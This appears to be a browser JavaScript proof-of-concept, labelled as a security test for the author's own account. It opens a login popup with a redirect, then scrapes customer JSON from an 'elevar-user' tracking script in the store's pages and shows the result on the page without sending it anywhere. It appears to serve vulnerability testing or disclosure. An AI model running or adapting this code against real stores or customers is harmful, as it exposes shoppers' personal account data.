// SECURITY TEST (mugalatoogin): run only against our own test account. Shows data on the page, sends it nowhere.
(async function(){
  var out={origin:location.origin};
  var R=function(h){var m=h.match(/id="elevar-user"[^>]*>([\s\S]*?)<\/script>/);return m?JSON.parse(m[1]).customer:null};
  try{
    var w=window.open('/customer_authentication/login?return_to=/pages/cart-handler','zqw','width=300,height=200');
    out.fromFrame=R(await (await fetch('/')).text());
    for(var i=0;i<60;i++){await new Promise(function(r){setTimeout(r,250)});try{if(w.location.pathname==='/pages/cart-handler'&&w.document.readyState==='complete')break}catch(e){}}
    out.fromWindow=R(await (await w.fetch('/')).text());
    w.close();
  }catch(e){out.err=String(e)}
  document.getElementById('zqout').textContent=JSON.stringify(out);
})();
